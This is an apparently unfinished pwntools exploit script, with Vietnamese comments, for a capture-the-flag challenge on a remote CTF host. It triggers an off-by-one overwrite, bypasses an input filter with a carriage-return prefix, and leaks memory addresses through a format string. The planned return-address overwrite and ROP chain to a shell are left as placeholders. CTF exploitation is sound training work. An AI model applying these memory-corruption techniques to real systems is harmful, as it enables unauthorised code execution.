from pwn import *

# Kết nối
r = remote('yellow.chals.nitectf25.live', 1337)
# r = process('./chall') # Để debug local

def make_char(idx, type_c, name):
    r.sendlineafter(b'option', b'1')
    r.sendlineafter(b'index:', str(idx).encode())
    r.sendlineafter(b'>>', str(type_c).encode())
    r.sendlineafter(b'>>', name)

def action(idx, payload):
    r.sendlineafter(b'option', b'2')
    r.sendlineafter(b'index:', str(idx).encode())
    # Nếu vào được class 0 secret
    r.sendlineafter(b'leave..', payload)

# B1: Trigger Off-by-one để tạo Class 0
# Gửi 32 bytes 'A' -> byte thứ 33 (class) bị ghi đè thành \0
make_char(0, 1, b'A'*32)

# B2: Leak địa chỉ (Musl & Stack)
# Bypass filter bằng \r
payload_leak = b'\r' + b'%p|'*10
action(0, payload_leak)

r.recvuntil(b'\r')
leaks = r.recvline().decode().split('|')
# Phân tích leaks để tìm libc base và stack address chứa Ret Addr
# (Cần debug gdb local để biết offset chính xác của %p nào chứa libc/stack)

# Giả sử đã tính được:
# return_addr_loc = ...
# system_addr = ...
# pop_rdi = ...
# bin_sh = ...

# B3: Format String Attack (Ghi đè Ret Addr)
# Vì Musl không có OneGadget ổn định, ta dùng ROP chain ngắn
# Payload sẽ phức tạp, sử dụng pwntools fmtstr_payload nếu có thể,
# nhưng phải nhớ prefix '\r' để bypass.

log.info("Attempting to overwrite return address...")
# ... code tạo payload ghi đè ...

r.interactive()